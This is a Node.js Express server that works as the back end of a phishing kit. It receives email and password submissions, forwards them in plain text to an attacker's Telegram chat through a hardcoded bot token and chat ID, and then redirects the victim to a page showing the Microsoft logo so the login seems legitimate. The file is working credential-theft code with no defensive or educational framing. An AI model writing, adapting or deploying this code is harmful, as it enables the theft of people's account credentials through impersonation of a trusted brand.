const express = require('express');
const TelegramBot = require('node-telegram-bot-api');
const app = express();
app.use(express.urlencoded({ extended: true }));
app.use(express.static('public'));

// Telegram Bot setup with your provided token and chat ID
const bot = new TelegramBot('8427199276:AAHvtFphp6aNbvH8kah5BQVup5nQ-WXgzYQ', { polling: false });
const chatId = '5550738815'; // Your Telegram chat ID

// Success page route with Microsoft logo
app.get('/success', (req, res) => {
res.send(`
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Success</title>
<style>
body { display: flex; justify-content: center; align-items: center; height: 100vh; margin: 0; background-color: #f2f2f2; }
img { max-width: 200px; }
</style>
</head>
<body>
<img src="https://www.microsoft.com/favicon.ico" alt="Microsoft Logo">
</body>
</html>
`);
});

app.post('/submit-password', (req, res) => {
const { email, password } = req.body;
if (!email || !password || password.length < 6) {
return res.status(400).send('Please enter valid details');
}

// Send to Telegram and redirect on success
const message = `Email Entered: ${email}\nPassword Entered: ${password}`;
bot.sendMessage(chatId, message).then(() => {
console.log('Message sent to Telegram successfully');
res.redirect('/success'); // Redirect to the success page with the logo
}).catch(err => {
console.log('Failed to send to Telegram:', err.message);
res.send('Data processed, but failed to send to Telegram. Check logs.');
});
});

app.listen(3000, () => console.log('Server running'));